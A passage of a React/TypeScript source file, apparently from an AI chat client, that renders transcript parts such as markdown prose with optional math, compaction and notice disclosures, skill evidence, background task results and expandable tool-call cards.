  thead: ({ children }: any) => <thead>{children}</thead>,
  tbody: ({ children }: any) => <tbody>{children}</tbody>,
  tr: ({ children }: any) => <tr>{children}</tr>,
  th: ({ children }: any) => (
    <th className="border-b border-chat-border px-0 py-2 pr-6 text-left text-xs font-medium text-chat-foreground-secondary">
      {children}
    </th>
  ),
  td: ({ children }: any) => (
    <td className="border-b border-chat-border px-0 py-2 pr-6 align-top text-chat-foreground">
      {children}
    </td>
  ),
  a: ({ href, children }: any) => (
    // File links become buttons (never an <a href> to a local path); external
    // links route through the pane's onOpenExternal when it provides one.
    <MarkdownLink href={href}>
      <MarkdownLinkContext.Provider value={true}>{children}</MarkdownLinkContext.Provider>
    </MarkdownLink>
  ),
  blockquote: ({ children }: any) => (
    <blockquote className="my-2 rounded-lg bg-chat-surface px-3 py-2 text-chat-foreground-secondary">
      {children}
    </blockquote>
  ),
  img: ChatMarkdownImage,
};

let chatMathModule: typeof ChatMathModule | undefined;
let chatMathLoad: Promise<typeof ChatMathModule> | undefined;

/**
 * Whether a body carries math the renderer should be asked to draw. A price range
 * (`$5 and $10`) and a shell variable pair (`$PATH and $HOME`) are prose: math opens on
 * a non-digit and closes on a non-space, so neither becomes a formula.
 */
export function chatTextHasMath(text: string): boolean {
  if (/\$\$[\s\S]+?\$\$/.test(text)) return true;
  for (const match of text.matchAll(/\$(?!\s)([^$\n]+?)\$/g)) {
    const body = match[1]!;
    if (body.trim().length === 0) continue;
    if (/^\d/.test(body)) continue;
    if (/\s$/.test(body)) continue;
    return true;
  }
  return false;
}

/** The existing markdown pipeline, with math loaded only for opted-in assistant prose. */
export function ChatProseMarkdown({ text, assistant = false }: { text: string; assistant?: boolean }) {
  const { renderMath } = usePaneChatPreferences();
  const enabled = assistant && renderMath && chatTextHasMath(text);
  const [math, setMath] = useState<typeof ChatMathModule | undefined>(chatMathModule);
  const [loadError, setLoadError] = useState(false);
  useEffect(() => {
    if (!enabled || math) return;
    let active = true;
    chatMathLoad ??= import("./chatMath");
    void chatMathLoad.then((loaded) => {
      chatMathModule = loaded;
      if (active) setMath(loaded);
    }, () => {
      if (active) setLoadError(true);
    });
    return () => { active = false; };
  }, [enabled, math]);
  const components = CHAT_MARKDOWN_COMPONENTS;
  // With math off the prose is still markdown: remarkMath is only added when enabled, so
  // `$` stays literal on its own (see chatMath.test.tsx) without demoting the whole body
  // to plain text.
  const markdown = <>
    {loadError && <span role="status">Math renderer unavailable; showing source.</span>}
    <ReactMarkdown remarkPlugins={enabled && math ? CHAT_REMARK_PLUGINS_WITH_MATH : CHAT_REMARK_PLUGINS} rehypePlugins={enabled && math ? chatMathRehypePlugins : []} components={components} urlTransform={chatMarkdownUrlTransform}>
      {text}
    </ReactMarkdown>
  </>;
  return assistant ? <div className="chat-markdown">{markdown}</div> : markdown;
}

/** Markdown the page already carries, drawn the way the rest of the chat draws prose. */
const ReferenceProse: React.FC<{ text: string; className?: string; assistant?: boolean }> = ({ text, className, assistant }) => (
  <div
    className={cn(
      "text-sm leading-relaxed text-chat-foreground-secondary break-words select-text",
      className,
    )}
  >
    <ChatProseMarkdown text={text} assistant={assistant} />
  </div>
);

/**
 * The label a pane's turns carry when they are not a native transcript. It is a
 * disclosure, not an error: same-pane output is a legitimate answer, said out loud.
 */
export const ReferenceDisclosureBanner: React.FC<{ disclosure: string; className?: string }> = ({
  disclosure,
  className,
}) => (
  <div
    data-testid="reference-disclosure"
    role="note"
    className={cn(
      "flex items-start gap-2 rounded-lg border border-chat-border bg-chat-surface px-3 py-2 my-2 text-xs text-chat-foreground-secondary",
      className,
    )}
  >
    <Terminal aria-hidden="true" className="mt-0.5 size-3.5 shrink-0 text-chat-foreground-secondary" />
    <span className="min-w-0 break-words">{disclosure}</span>
  </div>
);

/** The disclosure for a whole page, or nothing at all when the page is native. */
export const ReferenceHistoryDisclosure: React.FC<{
  page: ReferenceHistoryPage;
  className?: string;
}> = ({ page, className }) => {
  const disclosure = referenceHistoryDisclosure(page);
  return disclosure === null ? null : (
    <ReferenceDisclosureBanner disclosure={disclosure} className={className} />
  );
};

/** The summary a compaction left; the conversation before it is what it sums up. */
export const ReferenceCompactionDisclosure: React.FC<{
  text: string;
  timestamp?: string | number | null;
  className?: string;
}> = ({ text, timestamp, className }) => {
  const dc = chatDensityClasses(useChatDensity());
  const time = formatReferenceTimestamp(timestamp);
  return (
    <details
      data-testid="reference-compaction"
      className={cn(
        "rounded-lg border border-chat-border bg-chat-surface px-3 my-1.5",
        className,
      )}
    >
      <summary className={cn("flex items-center gap-1.5 cursor-pointer rounded text-xs font-medium text-chat-foreground-secondary select-none focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring", dc.disclosureSummary)}>
        <CircleSlash aria-hidden="true" className="size-3.5 shrink-0" />
        <span>Conversation compacted</span>
        {time && (
          <span className="ml-auto shrink-0 font-mono text-xs text-chat-foreground-secondary">
            {time}
          </span>
        )}
      </summary>
      <div className="pb-2">
        <ReferenceProse text={text} />
      </div>
    </details>
  );
};

/**
 * Turns a `/tree` walked away from. No page of the live conversation can reach them, so
 * they are disclosed where the reader would look for them rather than dropped in silence.
 */
export const ReferenceAbandonedBranchDisclosure: React.FC<{
  abandoned: ReferenceAbandonedBranch;
  className?: string;
}> = ({ abandoned, className }) => {
  const dc = chatDensityClasses(useChatDensity());
  return (
  <details
    data-testid="reference-abandoned"
    className={cn(
      "w-full rounded-lg border border-chat-border bg-chat-surface px-3 my-1.5",
      className,
    )}
  >
    <summary className={cn("flex items-center gap-1.5 cursor-pointer rounded text-xs font-medium text-chat-foreground-secondary select-none focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring", dc.disclosureSummary)}>
      <Layers aria-hidden="true" className="size-3.5 shrink-0" />
      <span className="min-w-0">{referenceAbandonedSummary(abandoned)}</span>
    </summary>
    {abandoned.summary ? (
      <div className="pb-2">
        <ReferenceProse text={abandoned.summary} />
      </div>
    ) : (
      <p className="pb-2 text-xs text-chat-foreground-secondary">{REFERENCE_ABANDONED_NOTE}</p>
    )}
  </details>
  );
};

/** The runtime spoke, not the user: a quiet divider, its text on request. */
export const ReferenceNoticeDisclosure: React.FC<{
  text: string;
  source?: string | null;
  attempts?: number;
  timestamp?: string | number | null;
  className?: string;
}> = ({ text, source, attempts, timestamp, className }) => {
  const dc = chatDensityClasses(useChatDensity());
  const time = formatReferenceTimestamp(timestamp);
  const agentFailure = source === AGENT_FAILURE_SOURCE;
  return (
    <details
      data-testid={agentFailure ? "reference-agent-failure" : "reference-notice"}
      className={cn(
        "rounded-lg border border-chat-border bg-chat-surface px-3 my-1.5",
        className,
      )}
    >
      <summary className={cn("flex items-center gap-1.5 cursor-pointer rounded text-xs font-medium text-chat-foreground-secondary select-none focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring", dc.disclosureSummary)}>
        {agentFailure ? (
          <AlertCircle aria-hidden="true" className="size-3.5 shrink-0" />
        ) : (
          <Info aria-hidden="true" className="size-3.5 shrink-0" />
        )}
        <span className="min-w-0 truncate">{referenceNoticeLabel({ text, source, attempts })}</span>
        {time && (
          <span className="ml-auto shrink-0 font-mono text-xs text-chat-foreground-secondary">
            {time}
          </span>
        )}
        {agentFailure && <span className={cn("shrink-0", !time && "ml-auto")}>Details</span>}
      </summary>
      <pre className="pb-2 whitespace-pre-wrap break-words font-mono text-[0.8125rem] text-chat-foreground select-text">
        {text}
      </pre>
    </details>
  );
};

/** Skill evidence stays visible even when the surrounding work block is folded. */
export const ReferenceSkillEvidence: React.FC<{
  skill: ReferenceSkillActivity;
  className?: string;
}> = ({ skill, className }) => {
  const dc = chatDensityClasses(useChatDensity());
  return (
  <details
    data-testid="reference-skill"
    className={cn(
      "rounded-md border border-chat-border bg-chat-surface px-2 text-xs",
      className,
    )}
  >
    <summary className={cn("flex items-center gap-1.5 cursor-pointer rounded text-chat-foreground-secondary select-none focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring", dc.disclosureSummary)}>
      <BookOpen aria-hidden="true" className="size-3.5 shrink-0" />
      <span className="min-w-0 truncate">{skill.name}</span>
      <span
        className={cn(
          "ml-auto shrink-0 text-xs",
          skill.status === "failed" ? "text-chat-danger" : "text-chat-foreground-secondary",
        )}
      >
        {referenceSkillLabel(skill)}
      </span>
    </summary>
    <div className="pb-2 space-y-1 text-xs text-chat-foreground-secondary">
      <p>{referenceSkillDetail(skill)}</p>
      {skill.path && <code className="block truncate font-mono">{skill.path}</code>}
    </div>
  </details>
  );
};

/** One background task that ended: what it was, how it went, and what it found. */
export const ReferenceTaskResultRow: React.FC<{
  task: ReferenceTaskResult;
  className?: string;
}> = ({ task, className }) => {
  const dc = chatDensityClasses(useChatDensity());
  const Icon = REFERENCE_TASK_STATUS_ICONS[task.status];
  const meta = referenceTaskResultMeta(task);
  return (
    <details
      data-testid="reference-task-result"
      className={cn(dc.taskResultCard, className)}
    >
      <summary className={cn("flex items-center gap-2 cursor-pointer select-none focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring", dc.taskResultSummary)}>
        <Icon
          aria-hidden="true"
          className={cn(
            "size-3.5 shrink-0",
            task.status === "failed"
              ? "text-chat-danger"
              : task.status === "cancelled" || task.status === "unverifiable"
                ? "text-chat-foreground-tertiary"
                : task.status === "running"
                  ? "text-chat-foreground-secondary"
                  : "text-status-success",
          )}
        />
        <span className="min-w-0 flex-1">
          <span className="flex items-baseline gap-2">
            <span className="min-w-0 flex-1 truncate text-chat-foreground">{task.title}</span>
            <span
              data-testid="reference-status-badge"
              data-status={task.status}
              className="shrink-0 text-xs text-chat-foreground-secondary"
            >
              {referenceTaskStatusWord(task.status)}
            </span>
          </span>
          {meta.length > 0 && (
            <span className="block truncate font-mono text-xs text-chat-foreground-secondary">{meta}</span>
          )}
        </span>
        <ChevronDown aria-hidden="true" className="size-3.5 shrink-0 text-chat-foreground-secondary" />
      </summary>
      <div className={dc.taskResultBody}>
        {task.result.trim().length > 0 ? (
          <ReferenceProse text={task.result} />
        ) : (
          <p className="text-xs text-chat-foreground-secondary">
            The task reported no result.
          </p>
        )}
        {task.resultCut === true && (
          <p className="mt-1 text-xs text-chat-foreground-secondary">
            This is the first part of a longer result.
          </p>
        )}
      </div>
    </details>
  );
};

/** OmO's background tasks reported back: a card of what ended, each result on request. */
export const ReferenceTaskResultsBlock: React.FC<{
  part: ReferenceTaskResultsPart;
  className?: string;
  partKey?: string;
}> = ({ part, className, partKey }) => {
  if (part.tasks.length === 0) return null;
  const heading =
    part.tasks.length === 1
      ? "Background task ended"
      : `${part.tasks.length} background tasks ended`;
  return (
    <section
      data-testid="reference-task-results"
      data-part-key={partKey}
      aria-label={heading}
      className={cn("my-1.5 space-y-1.5", className)}
    >
      <p className="flex items-center gap-1.5 text-xs font-medium text-chat-foreground-secondary">
        <Layers aria-hidden="true" className="size-3.5" />
        <span>{heading}</span>
      </p>
      {part.tasks.map((task) => (
        <ReferenceTaskResultRow key={task.id} task={task} />
      ))}
    </section>
  );
};

/**
 * An image the page names but does not carry. Without a resolver for its owning host the
 * ref is shown as a labelled chip: a fabricated URL would be a lie about where it lives.
 */
export const ReferenceImagePart: React.FC<{
  part: ReferenceImageRefPart;
  context?: ReferencePartRenderContext;
  className?: string;
}> = ({ part, context, className }) => {
  const src = context?.resolveImageUrl?.(part) ?? null;
  if (src !== null && src !== "") {
    return (
      <div className={cn("max-w-[12.5rem]", className)}>
        <ZoomableImage
          src={src}
          originalSrc={() => context?.resolveImageUrl?.(part, true) ?? null}
          alt={part.mediaType}
          thumbnailTestId="reference-image"
        />
      </div>
    );
  }
  return (
    <div
      data-testid="reference-image-unresolved"
      className={cn(
        "flex items-center gap-2 rounded-lg border border-chat-border bg-chat-surface px-2.5 py-1.5 text-xs text-chat-foreground-secondary",
        className,
      )}
    >
      <ImageIcon aria-hidden="true" className="size-3.5 shrink-0" />
      <span className="truncate max-w-[10rem] font-mono">{part.ref}</span>
      <span className="text-xs text-chat-foreground-secondary">{part.mediaType}</span>
    </div>
  );
};

/**
 * One tool call of a native transcript: the row reads as verb + object until opened, and
 * the opened detail is the call's own input, output, skill evidence and returned images.
 */
export const ReferenceToolPartCard: React.FC<{
  part: ReferenceToolPart;
  context?: ReferencePartRenderContext;
  className?: string;
  partKey?: string;
}> = ({ part, context, className, partKey }) => {
  const dc = chatDensityClasses(useChatDensity());
  const status = part.status ?? null;
  const isError = Boolean(part.error) || status === "failed";
  const running = status === "running";
  const [expanded, setExpanded] = useState(isError);
  const wasErrorRef = useRef(isError);
  useEffect(() => {
    if (isError && !wasErrorRef.current) setExpanded(true);
    wasErrorRef.current = isError;
  }, [isError]);
  const images = part.images ?? [];
  const outputRef = part.outputRef ?? null;
  const onRequestWholeOutput = context?.onRequestWholeOutput;
  const canRequestWholeOutput = outputRef !== null && onRequestWholeOutput !== undefined;
  const payloadRef = part.outputPayload ?? null;
  const onLoadPayload = context?.onLoadPayload;
  const canLoadPayload = payloadRef !== null && onLoadPayload !== undefined;
  const loadingPayload = payloadRef !== null && context?.loadingPayloadRef === payloadRef.ref;
  const loadedPayload = payloadRef !== null ? context?.loadedPayloads?.[payloadRef.ref] ?? null : null;
  const loadedBody =
    loadedPayload !== null && (loadedPayload.status === "loaded" || loadedPayload.status === "truncated")
      ? loadedPayload.body
      : null;
  const effectiveOutput = loadedBody ?? part.output;
  const exitCode = partExitCode(part);
  const shownOutput = running ? tailLines(effectiveOutput) : effectiveOutput;
  const isCapped = shownOutput.length > 800 || shownOutput.split("\n").length > 14;
  const showLoadPayloadButton =
    canLoadPayload && payloadRef !== null && loadedPayload?.status !== "loaded" && loadedPayload?.status !== "truncated";
  const canExpand = Boolean(
    part.input || effectiveOutput || images.length > 0 || canRequestWholeOutput || canLoadPayload || loadedPayload !== null,
  );
  const loading = outputRef !== null && context?.loadingOutputRef === outputRef;
  const firstLine = part.input.trim().split("\n")[0] ?? "";

  const labelNode = part.summary ? (
    <span>{part.summary}</span>
  ) : (
    <>
      <span>{getToolVerb(part.name)}</span>
      {firstLine && (
        <>
          {" "}
          <span className="font-mono">{firstLine}</span>
        </>
      )}
    </>
  );

  const expandedPanel = (
    <div
      className={cn(
        "ml-[1.375rem] mt-1 mb-1.5 max-h-72 space-y-1.5 overflow-y-auto scrollbar-sleek",
        dc.toolCallBody,
        isCapped && "chat-code-capped",
      )}
    >
      {part.input && (
        <pre
          data-testid="reference-tool-input"
          tabIndex={0}
          className="font-mono text-[0.8125rem] leading-relaxed text-chat-foreground whitespace-pre-wrap break-words select-text"
        >
          {part.input}
        </pre>
      )}
      {effectiveOutput && (
        <pre
          data-testid="reference-tool-output"
          data-live={running || undefined}
          tabIndex={0}
          className="font-mono text-[0.8125rem] leading-relaxed text-chat-foreground whitespace-pre-wrap break-words select-text"
        >
          {shownOutput}
          {running && effectiveOutput.length > shownOutput.length && (
            <span className="block text-xs text-chat-foreground-tertiary">Showing the latest output only; the command is still running.</span>
          )}
        </pre>
      )}
      {loadedPayload !== null && loadedPayload.status === "truncated" && (
        <p data-testid="reference-payload-status" className="text-xs text-chat-foreground-tertiary">
          Output truncated at host limit ({loadedPayload.byteLength} bytes).
        </p>
      )}
      {loadedPayload !== null && (loadedPayload.status === "expired" || loadedPayload.status === "notFound" || loadedPayload.status === "unavailable") && (
        <p data-testid="reference-payload-status" className="text-xs text-chat-foreground-secondary">
          Full output is no longer available on the host.
        </p>
      )}
      {exitCode !== null && (
        <p
          data-testid="tool-call-exit-code"
          className={cn("font-mono text-xs", exitCode === 0 ? "text-chat-foreground-secondary" : "text-chat-danger")}
        >
          exit {exitCode}
        </p>
      )}
      {images.length > 0 && (
        <div className="flex flex-wrap gap-2">
          {images.map((image) => (
            <ReferenceImagePart
              key={image.ref}
              part={{ kind: "image", mediaType: image.mediaType, ref: image.ref }}
              context={context}
            />
          ))}
        </div>
      )}
      {canRequestWholeOutput && (
        <button
          type="button"
          data-testid="reference-tool-whole-output"
          disabled={loading}
          onClick={() => onRequestWholeOutput(outputRef)}
          className={cn(
            "rounded-md border border-chat-border bg-chat-surface-raised px-3 text-chat-foreground transition-colors hover:bg-chat-surface-hover disabled:opacity-60 focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring",
            dc.trayActionButton,
          )}
        >
          {loading
            ? "Loading the whole output…"
            : `Show the whole output${part.outputSize !== undefined && part.outputSize !== null ? ` (${part.outputSize} characters)` : ""}`}
        </button>
      )}
      {showLoadPayloadButton && payloadRef !== null && (
        <button
          type="button"
          data-testid="reference-load-payload"
          aria-busy={loadingPayload || undefined}
          disabled={loadingPayload}
          onClick={() => {
            if (payloadRef !== null && onLoadPayload) onLoadPayload(payloadRef);
          }}
          className={cn(
            "rounded-md border border-chat-border bg-chat-surface-raised px-3 text-chat-foreground transition-colors hover:bg-chat-surface-hover disabled:opacity-60 focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring",
            dc.trayActionButton,
          )}
        >
          {loadingPayload ? "Loading details…" : "Load details"}
        </button>
      )}
    </div>
  );

  return (
    <WorkRow
      containerTestId="reference-tool-part"
      label={
        <>
          {labelNode}
          {part.error && status == null && (
            <>
              {" "}
              <span className="text-chat-danger">failed</span>
            </>
          )}
        </>
      }
      trailing={
        running || status != null ? (
          <span className="inline-flex shrink-0 items-center gap-2">
            {running && <WorkRowDuration running />}
            {status != null && <ReferenceStatusBadge status={status} />}
          </span>
        ) : undefined
      }
      canExpand={canExpand}
      expanded={expanded}
      onToggle={() => setExpanded((prev) => !prev)}
      isError={isError}
      isRunning={running}
      className={className}
      partKey={partKey}
      expandedContent={expandedPanel}
    />
  );
};

/**
 * The skills a turn recorded, as the reference lists them: `tool.skill` on a tool call and a
 * turn's own skill part, deduplicated per turn by evidence and document, last attempt winning
 * (`src/lib/skillActivity.ts` `turnSkills`, which reads both kinds).
 *
 * The reference filters `skill` parts out of the parts it renders in order
 * (`ChatView.tsx:322`), so this list is the only place a standalone skill part is drawn.
 */
export function referenceTurnSkills(parts: readonly ReferencePart[]): ReferenceSkillActivity[] {
  const skills = new Map<string, ReferenceSkillActivity>();
  for (const part of parts) {
    if (part.kind !== "tool" && part.kind !== "skill") continue;
    const skill = part.skill;
    if (!skill) continue;
    skills.set(`${skill.evidence}:${skill.path ?? skill.name}`, skill);
  }
  return [...skills.values()];
}

/** Skill evidence a turn recorded: kept visible whether or not the work block is folded. */
export const ReferenceTurnSkills: React.FC<{
  parts: readonly ReferencePart[];
  className?: string;
}> = ({ parts, className }) => {
  const skills = referenceTurnSkills(parts);
  if (skills.length === 0) return null;
  return (
    <div
      data-testid="reference-turn-skills"
      role="group"
      aria-label="Skill activity"
      className={cn("w-full flex flex-col gap-1 my-1", className)}
    >
      {skills.map((skill) => (
        <ReferenceSkillEvidence
          key={`${skill.evidence}:${skill.path ?? skill.name}`}
          skill={skill}
        />
      ))}
    </div>
  );
};

/** One part of a turn, drawn for what it is. */
export const ReferencePartView: React.FC<{
  part: ReferencePart;
  context?: ReferencePartRenderContext;
  timestamp?: string | number | null;
  className?: string;
  mathInProse?: boolean;
  /**
   * Find draws a prose part as highlighted text instead of markdown, so the
   * match marks (and next/prev's scroll target) are real elements in the DOM.
   */
  highlightProse?: ((part: ReferencePart) => React.ReactNode) | null;
  /** This thinking part is the one the agent is writing right now. */
  live?: boolean;
}> = ({ part, context, timestamp, className, mathInProse = false, highlightProse = null, live = false }) => {
  const dc = chatDensityClasses(useChatDensity());
  switch (part.kind) {
    case "text":
      if (highlightProse) {
        return (
          <p
            className={cn(
              "whitespace-pre-wrap text-chat-foreground break-words select-text",
              dc.proseHighlight,
              className,
            )}
          >
            {highlightProse(part)}
          </p>
        );
      }
      // Turn body prose matches the user bubble and plain assistant body via chatDensityClasses;
      // ReferenceProse's smaller secondary style stays for summaries and task results.
      return (
        <ReferenceProse
          text={part.text}
          assistant={mathInProse}
          className={cn(dc.prose, "text-chat-foreground", className)}
        />
      );
    case "thinking":
      return <ThinkingBlock text={part.text} streaming={live} />;
    // A skill chip is drawn once, by the turn's skill list: the reference filters `skill` out of
    // the parts it renders in order (`ChatView.tsx:322`).
    case "skill":
      return null;
    case "tool":
      return <ReferenceToolPartCard part={part} context={context} className={className} />;
    case "image":
      return <ReferenceImagePart part={part} context={context} className={className} />;
    case "compact":
      return (
        <ReferenceCompactionDisclosure text={part.text} timestamp={timestamp} className={className} />
      );
    case "notice":
      return (
        <ReferenceNoticeDisclosure
          text={part.text}
          source={part.source}
          attempts={part.attempts}
          timestamp={timestamp}
          className={className}
        />
      );
    case "taskResult":
      return <ReferenceTaskResultsBlock part={part} className={className} />;
    default: {
      // Kinds the frozen union may grow into: a proposed plan.
      // Anything else renders nothing new, exactly as before.
      if (isPlanPart(part)) {
        return (
          <ProposedPlanCard
            planMarkdown={planPartMarkdown(part)}
            className={className}
            renderMarkdown={(markdown) => <ChatProseMarkdown text={markdown} assistant />}
          />
        );
      }
      return null;
    }
  }
};

function referenceMemberHidden(part: ReferencePart, hideWork: boolean): boolean {
  return hideWork && (part.kind === "tool" || part.kind === "thinking");
}

function renderReferenceWorkMember(
  member: ReferenceWorkMember,
  nesting: ReferenceWorkNesting,
  context: ReferencePartRenderContext | undefined,
): React.ReactNode {
  const { part, index } = member;
  const key = referencePartKey(part, index);
  if (part.kind === "tool") {
    const nested = nestedTasksForTool(part, nesting);
    return (
      <div key={key} className="flex flex-col gap-1">
        <ReferenceToolPartCard part={part} context={context} partKey={key} />
        {nested.length > 0 && (
          <div data-testid="reference-nested-tasks" className="ml-7 flex flex-col gap-1">
            {nested.map((nestedTask) => (
              <ReferenceTaskResultRow key={nestedTask.id} task={nestedTask} />
            ))}
          </div>
        )}
      </div>
    );
  }
  if (part.kind === "taskResult") {
    const local = nesting.localTasks.get(index) ?? part.tasks;
    if (local.length === 0) return null;
    return (
      <ReferenceTaskResultsBlock
        key={key}
        part={local === part.tasks ? part : { ...part, tasks: local }}
        partKey={key}
      />
    );
  }
  return null;
}

/** Every part of one turn, in the order the transcript recorded them. */
export const ReferencePartList: React.FC<{
  parts: readonly ReferencePart[];
  /** Skip tool and thinking parts; keys stay on the original index so the rest never remount. */
  hideWork?: boolean;
  context?: ReferencePartRenderContext;
  timestamp?: string | number | null;
  className?: string;
  mathInProse?: boolean;
  /** Find draws prose parts as highlighted text so matches are in the DOM. */
  highlightProse?: ((part: ReferencePart) => React.ReactNode) | null;
  /** The agent is thinking right now: a trailing thinking part draws as live. */
  liveThinking?: boolean;
}> = ({
  parts,
  hideWork = false,
  context,
  timestamp,
  className,
  mathInProse = false,
  highlightProse = null,
  liveThinking = false,
}) => {
  const nesting = planReferenceWorkNesting(parts);
  const segments = groupReferenceWorkParts(parts);
  const anyVisible = segments.some((segment) => {
    if (segment.kind === "part") return !referenceMemberHidden(segment.part, hideWork);
    return segment.members.some((member) => {
      if (referenceMemberHidden(member.part, hideWork)) return false;
      if (member.part.kind === "taskResult") {
        return (nesting.localTasks.get(member.index) ?? member.part.tasks).length > 0;
      }
      return true;
    });
  });
  if (!anyVisible) return null;
  return (
    <div data-testid="reference-parts" className={cn("w-full flex flex-col gap-1.5", className)}>
      {segments.map((segment) => {
        if (segment.kind === "part") {
          if (referenceMemberHidden(segment.part, hideWork)) return null;
          return (
            <ReferencePartView
              key={referencePartKey(segment.part, segment.index)}
              part={segment.part}
              mathInProse={mathInProse}
              context={context}
              timestamp={timestamp}
              highlightProse={highlightProse}
              live={liveThinking && segment.part.kind === "thinking" && segment.index === parts.length - 1}
            />
          );
        }
        const visible = segment.members.filter((member) => !referenceMemberHidden(member.part, hideWork));
        const rowNodes = visible
          .map((member) => renderReferenceWorkMember(member, nesting, context))
          .filter((node) => node !== null);
        if (rowNodes.length === 0) return null;
        if (!referenceWorkGroupNeedsChrome(segment.members)) {
          return <React.Fragment key={segment.key}>{rowNodes}</React.Fragment>;
        }
        return (
          <ReferenceWorkGroup
            key={segment.key}
            groupKey={segment.key}
            label={referenceWorkGroupLabel(segment.members, nesting)}
            summary={referenceWorkActivitySummary(segment.members, nesting)}
            running={referenceWorkGroupRunning(segment.members)}
            completed={referenceWorkGroupCompleted(segment.members)}
            status={referenceWorkGroupSharedStatus(segment.members)}
          >
            {rowNodes}
          </ReferenceWorkGroup>
        );
      })}
    </div>
  );
};

/**
 * The page before this one: a button that keeps its height in every state, and the mark
 * that says the conversation has no more to reach.
 */
export const ReferenceOlderPageControl: React.FC<{
  hasOlder: boolean;
  loadedOlder?: boolean;
  state?: ReferenceOlderState;
  onLoadOlder?: () => void;
  className?: string;
}> = ({ hasOlder, loadedOlder = false, state = "idle", onLoadOlder, className }) => {
  const dc = chatDensityClasses(useChatDensity());
  if (hasOlder) {
    return (
      <div className={cn("flex justify-center my-2", className)}>
        <button
          type="button"
          data-testid="reference-older-button"
          disabled={state === "loading"}
          onClick={() => onLoadOlder?.()}
          className={cn(
            "flex items-center gap-1.5 rounded-full border border-chat-border bg-chat-surface text-chat-foreground-secondary transition-colors hover:text-chat-foreground disabled:opacity-60 focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring",
            dc.scrollPill,
          )}
        >
          <ArrowUp aria-hidden="true" className="size-3.5" />
          <span>{referenceOlderControlLabel(state)}</span>
        </button>
      </div>
    );
  }
  if (loadedOlder) {
    return (
      <p
        data-testid="reference-older-endcap"
        className={cn("my-2 text-center text-xs text-chat-foreground-secondary", className)}
      >
        Beginning of conversation
      </p>
    );
  }
  return null;
};
